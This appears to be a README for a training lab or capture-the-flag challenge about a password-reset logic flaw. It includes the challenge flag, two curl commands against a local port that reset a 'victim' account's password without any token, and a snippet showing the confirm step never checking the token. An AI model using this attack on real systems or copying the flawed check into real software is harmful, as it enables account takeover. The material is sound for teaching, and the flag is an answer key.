# Password-Reset Logic Flaw — Hard

**Category:** 08-business-logic
**Flag:** `FLAG{password_reset_flaw_hard_ok}`

## Objective

The token itself is now single-use and expires in 5 minutes — genuinely
fixed. You don't actually need it at all.

## Run

```bash
./run.sh   # port 16503
```

## Curl

```bash
curl -s -X POST http://localhost:16503/api/reset/request -H 'Content-Type: application/json' -d '{"username":"victim"}'
curl -s -X POST http://localhost:16503/api/reset/confirm -H 'Content-Type: application/json' -d '{"username":"victim","newPassword":"pwned"}'
```

## The Bug

```js
if (!pendingResets[username]) return res.status(400)...;   // 🚨 checks a per-USERNAME flag
// `token` from the request body is never read, never compared, never verified
```

The confirm step was refactored at some point to track "does this user
have an outstanding reset" as a simple flag — and the actual secret
token, the one thing that's supposed to prove you received the email,
quietly stopped mattering. Triggering a reset for someone else's
username is enough on its own; you never need to intercept anything.
